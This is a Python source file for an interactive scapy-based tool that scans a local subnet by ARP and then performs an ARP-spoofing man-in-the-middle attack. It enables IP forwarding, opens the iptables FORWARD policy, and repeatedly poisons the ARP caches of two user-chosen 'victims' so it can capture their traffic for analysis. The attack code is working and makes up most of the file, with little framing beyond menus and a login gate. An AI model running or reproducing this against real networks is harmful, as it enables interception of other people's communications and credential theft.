import getpass # help to take password as input
import bcrypt
from dotenv import load_dotenv
import os
from scapy.all import *
from dataclasses  import dataclass
import netifaces
from threading import Lock
from multiprocessing import Process,Manager,Event as ProcessEvent
import time
from threading import Thread,Event as ThreadEvent
from analyze import analyze_traffic
import os
load_dotenv()

@dataclass
class Login:
    status:bool
    message:str

@dataclass
class Device:
    ip:str
    mac:str
    name:str=None


Live_Machines=[]

work_iface=""
work_ip_address=""
work_hw_address=""
work_ip_netmask=""
work_network_address=""
work_broadcast_address=""
#Utils
def chk_work_iface_exist():
    global work_iface
    if len(work_iface)==0:
        print("Select work Interface first")
        return False
    else:
        return True


def get_login():
    username=input("Enter what i call u master : ")
    password=getpass.getpass("The Key : ")

    try:
        ADMIN_USERNAME=os.getenv("ADMIN_USERNAME")
        ADMIN_HASHED_PASSWORD=os.getenv("ADMIN_HASHED_PASSWORD")
    except:
        return Login(status=False,message="500 > Issue in System")
    if(username!=ADMIN_USERNAME):
        print(ADMIN_USERNAME)
        return Login(status=False,message="Invalid Credentials")
    if(not bcrypt.checkpw(password.encode('utf-8'),ADMIN_HASHED_PASSWORD.encode())):
        return Login(status=False,message="Invalid Credentials")
    return Login(status=True,message="Welcome Home : - ")

def set_my_iface():
    curr_ifaces=get_if_list()
    for i in range(1,len(curr_ifaces)+1):
        print(f" Choose {i} for {curr_ifaces[i-1]}")
    user_choice=int(input("Enter the option number : "))
    global work_iface,work_ip_address,work_hw_address,work_ip_netmask
    work_iface=curr_ifaces[user_choice-1]
    work_ip_address=get_if_addr(work_iface)
    work_hw_address=get_if_hwaddr(work_iface)
    info=netifaces.ifaddresses(work_iface)[netifaces.AF_INET][0]
    work_ip_netmask=info['netmask']
    print(f"Setting {curr_ifaces[user_choice-1]} as Global Inteface to work")
    return


def get_my_iface():
    if len(work_iface)==0:
        print("Work Interface hasn't been set")
    else:
        print(f" Curent Work Interface \r\n iface : {work_iface}\r\n ip_address : {work_ip_address}\r\n hw_address : {work_hw_address}\r\n netmask : {work_ip_netmask}")
    print("""
1 . Select/Update an interface as work iface
2 . return to home
""")
    user_choice=int(input("Enter the option number : "))
    match user_choice:
        case 1:
            set_my_iface()
        case 2:
            return


def get_mac_address(ip: str):
    if not chk_work_iface_exist():
        return 

    if work_ip_address == ip:
        print(f"{ip} belongs to this machine ({work_iface})")
        return

    packet = (
        Ether(dst="ff:ff:ff:ff:ff:ff") /
        ARP(pdst=ip)
    )
    resp = srp1(
        packet,
        timeout=2,
        verbose=0,
        iface=work_iface
    )

    if resp and resp.haslayer(ARP):
        return Device(
            ip=resp[ARP].psrc,mac=resp[ARP].hwsrc
        )
    else:
        return

def get_network_address():
    work_ip_address_as_list=work_ip_address.split(".")
    work_ip_netmask_as_list=work_ip_netmask.split(".")
    host_ip=""
    number_of_hosts=1
    for i in range(0,4):
        netmask_octet_value=int(work_ip_netmask_as_list[i])
        if(netmask_octet_value==255):
            host_ip+=work_ip_address_as_list[i]
        elif(netmask_octet_value==0):
            host_ip+=str(0)
        else:
            host_ip+=str(netmask_octet_value &  int(work_ip_address_as_list[i]))
        number_of_hosts*=(256-netmask_octet_value)
        if i==3:
            break
        host_ip+="."
    
    return host_ip,number_of_hosts

def ip_to_int(ip:str):
    ip_in_list=ip.split(".")
    ip_value=0
    for i in range(0,4):
        ip_value+=(int(ip_in_list[4-1-i])*(256**i))
    return ip_value

def int_to_ip(ip:int):
    a=ip//256**3
    b=(ip//256**2)%256
    c=(ip//256)%256
    d=ip%256
    return f"{a}.{b}.{c}.{d}"

def create_ip(network_address: str, possible_ips: int):
    network_addr_value = ip_to_int(network_address)
    ips = []

    offset = 0
    while offset < possible_ips:
        new_ip = network_addr_value + offset
        ips.append(int_to_ip(new_ip))
        offset += 1

    return ips

def probe_mac_address(ip: str,iface):
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    resp = srp1(packet, timeout=2,retry=2,verbose=0, iface=iface)
    if resp and resp.haslayer(ARP):
        return Device(ip=resp[ARP].psrc, mac=resp[ARP].hwsrc)
    
def scan_agent(start_index, end_index, ips, answer_array, net_addr, brd_addr, self_ip,iface):
    for i in range(start_index, end_index):
        if ips[i] in (brd_addr, net_addr, self_ip):
            continue
        device = probe_mac_address(ips[i],iface)
        if device:
            answer_array.append(device)
def start_network_scan():
    if not chk_work_iface_exist():
        return

    host_ip, number_of_hosts = get_network_address()

    possible_ips = create_ip(host_ip, number_of_hosts)

    print(f"Network Address: {host_ip}")
    print(f"Total IPs: {len(possible_ips)}")
    work_broadcast_address=possible_ips[-1]
    work_network_address=possible_ips[0]
    with Manager() as manager:
        machine_array=manager.list()
        start_index=0
        each_thread_load=number_of_hosts//10
        processes=[]
        for i in range(1,11):
            end_index=start_index+each_thread_load
            if i==10:
                end_index=number_of_hosts
            processes.append(Process(target=scan_agent,args=(start_index,end_index,possible_ips,machine_array,work_network_address,work_broadcast_address,work_ip_address,work_iface)))
            start_index=end_index
        for process in processes:
            process.start()
        for process in processes:
            process.join()
        global Live_Machines
        Live_Machines=list(machine_array)
        
    print("""  NETWORK TABLE \r\n""")
    for i in range(1,len(Live_Machines)+1):
        print(f"{i} . {Live_Machines[i-1].ip}    ----   {Live_Machines[i-1].mac}    -----  {Live_Machines[i-1].name}\r\n")
def create_spoof_arp_reply(device1:Device,device2:Device,iface,stop_event):
    while not stop_event.is_set():
        sendp(Ether(dst=device1.mac)/ARP(op=2,pdst=device1.ip,hwdst=device1.mac,psrc=device2.ip),iface=iface,verbose=0)
        sendp(Ether(dst=device2.mac)/ARP(op=2,pdst=device2.ip,hwdst=device2.mac,psrc=device1.ip),iface=iface,verbose=0)
        time.sleep(1.5)
    for i in range(4):
        sendp(Ether(dst=device1.mac)/ARP(op=2,pdst=device1.ip,hwdst=device1.mac,psrc=device2.ip,hwsrc=device2.mac),iface=iface,verbose=0)
        sendp(Ether(dst=device1.mac)/ARP(op=2,pdst=device2.ip,hwdst=device2.mac,psrc=device1.ip,hwsrc=device1.mac),iface=iface,verbose=0)
        time.sleep(1.5)




def setup_mitm():
    if not chk_work_iface_exist():
        print("Setup the work interface Mann..")
        return
    if len(Live_Machines) == 0:
        print("Do a network scan first ")
        return

    victim_1 = int(input("Enter id of vitim 1 from the generated Network Table"))
    victim_2 = int(input("Enter id of vitim 2 from the generated Network Table"))
    stop_event = ProcessEvent()
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    os.system("iptables -P FORWARD ACCEPT")
    p = Process(target=create_spoof_arp_reply, args=(Live_Machines[victim_1-1], Live_Machines[victim_2-1], work_iface, stop_event))
    p.start()

    analyze_thread = None
    analyze_stop = ThreadEvent()

    while True:
        print("""
    1 .  Start Analyze
    2 .  Stop Analyze
    3 .  Stop Arp Spoof & Exit MITM
""")
        user_choice = int(input("Enter user choice "))
        match user_choice:
            case 1:
                if analyze_thread is None or not analyze_thread.is_alive():
                    analyze_stop.clear()
                    analyze_thread = Thread(target=analyze_traffic, args=(Live_Machines[victim_1-1], Live_Machines[victim_2-1], work_iface, work_ip_address, analyze_stop), daemon=True)
                    analyze_thread.start()
            case 2:
                analyze_stop.set()
            case 3:
                analyze_stop.set()
                stop_event.set()
                p.join(timeout=5)
                return
def get_home():
    while True:
        print("""
        1 . Get my Interfaces Information
        2 . GET MAC for any curr work_iface subnet IP
        3 . Make the current VM as a MiTM
        4 . Get Active Machines on the subnet
        5 . exit
    """)
        user_choice=int(input("Enter the option number : "))
        match user_choice:
            case 1:
                get_my_iface()
            case 2:
                user_input_ip=input("Enter any ip belong to curr iface subnet : ")
                get_mac_address(user_input_ip)
            case 3:
                setup_mitm()
            case 4:
                start_network_scan()
            case 5:
                return
if __name__=="__main__":
    try:
        print("Welcome Master who we are going to see today , just tell me the name i will do everythin to bend them , but first are u the master ")
        login_resp=get_login()
        if login_resp.status==False:
            print(login_resp.message)
        elif login_resp.status==True:
            print(login_resp.message)
            get_home()
        print("ThanskYou")
    except KeyboardInterrupt as ex:
        print("\r\nCALM DOWN")